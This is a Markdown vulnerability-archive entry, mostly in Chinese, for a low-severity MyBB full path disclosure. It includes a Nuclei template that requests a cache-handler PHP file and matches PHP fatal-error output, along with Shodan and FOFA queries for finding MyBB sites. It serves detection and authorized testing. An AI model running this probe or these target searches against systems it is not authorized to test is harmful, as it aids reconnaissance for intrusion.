---
title: 'mybb-full-path-disclosure: MyBB - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: MyBB
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mybb-full-path-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/uEjdGdJFNBKUvYbYgAiMnV6IdDzI1GoIYRl7S2CFQv67fpGoOiQR_zFELedexIKe0eCgwkpyTt09tBv9DUQpSqRQDA0
references:
- https://pentest-tools.com/vulnerabilities-exploits/mybb-full-path-disclosure_28560
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/mybb-full-path-disclosure.yaml
- https://mybb.com/versions/security-issues/
- https://exchange.xforce.ibmcloud.com/vulnerabilities/25337
- https://mybb.com/versions/1.8.4/
- https://mybb.com/versions/1.8.6/
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://www.openwall.com/lists/oss-security/2016/11/10/8
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
---

# mybb-full-path-disclosure: MyBB - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uEjdGdJFNBKUvYbYgAiMnV6IdDzI1GoIYRl7S2CFQv67fpGoOiQR_zFELedexIKe0eCgwkpyTt09tBv9DUQpSqRQDA0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：MyBB
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

Detected MyBB forum software exposed the server's full filesystem path through PHP fatal errors when files that implemented interfaces were accessed without dependencies.

## PoC

```yaml
id: mybb-full-path-disclosure

info:
  name: MyBB - Full Path Disclosure
  author: 0x_Akoko
  severity: low
  description: |
    Detected MyBB forum software exposed the server's full filesystem path through PHP fatal errors when files that implemented interfaces were accessed without dependencies.
  reference:
    - https://mybb.com/
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"MyBB"
    fofa-query: body="Powered by MyBB"
  tags: mybb,misconfig,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/inc/cachehandlers/disk.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "Uncaught Error")'
        condition: and
# digest: 4a0a00473045022034abfde175522446010d58e2c1b7c758c230b18a686f20fa163823f443fe668b0221008098d6227dda84e47e558e8b8f0539eb3325f7d0be63c9af40e893eacfe3858b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_mybb-full-path-disclosure-mybb-full-path-disclosure.yaml`](../../pocs/2026/2026_mybb-full-path-disclosure-mybb-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mybb-full-path-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/mybb-full-path-disclosure_28560
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/mybb-full-path-disclosure.yaml
- https://mybb.com/versions/security-issues/
- https://exchange.xforce.ibmcloud.com/vulnerabilities/25337
- https://mybb.com/versions/1.8.4/
- https://mybb.com/versions/1.8.6/
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://www.openwall.com/lists/oss-security/2016/11/10/8
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
